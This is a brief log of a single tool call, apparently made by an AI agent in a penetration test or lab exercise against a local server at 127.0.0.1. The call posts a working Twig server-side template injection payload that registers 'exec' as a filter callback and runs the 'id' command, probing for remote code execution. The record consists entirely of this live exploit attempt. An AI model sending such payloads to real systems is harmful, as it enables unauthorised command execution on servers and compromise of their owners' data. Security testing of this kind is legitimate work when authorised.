# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if _self.env or registerUndefinedFilterCallback triggers template evaluation or sandbox error","directly_call_identifier":"twig_ssti_self_env_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

